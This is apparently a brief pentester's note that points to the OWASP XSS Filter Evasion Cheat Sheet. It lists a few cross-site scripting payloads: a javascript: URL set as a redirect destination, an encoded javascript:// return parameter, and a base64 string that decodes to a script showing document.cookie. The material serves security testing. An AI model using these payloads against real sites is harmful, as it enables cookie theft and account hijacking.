https://cheatsheetseries.owasp.org/cheatsheets/XSS_Filter_Evasion_Cheat_Sheet.html  
  
in URL:
```
"destinationUrl": "javascript:alert(document.cookie)",
```
or
```
https://xyz.com/?return=javascript://%250Alert(document.location=document.cookie)

```
base64
```
;base64,PHNjcmlwdD5hbGVydCgiY29va2llOiAiK2RvY3VtZW50LmNvb2tpZSk8L3NjcmlwdD4=#?someRandomParam1=blah&someRandomParam2=blah
<script>alert("cookie: "+document.cookie)</script>
```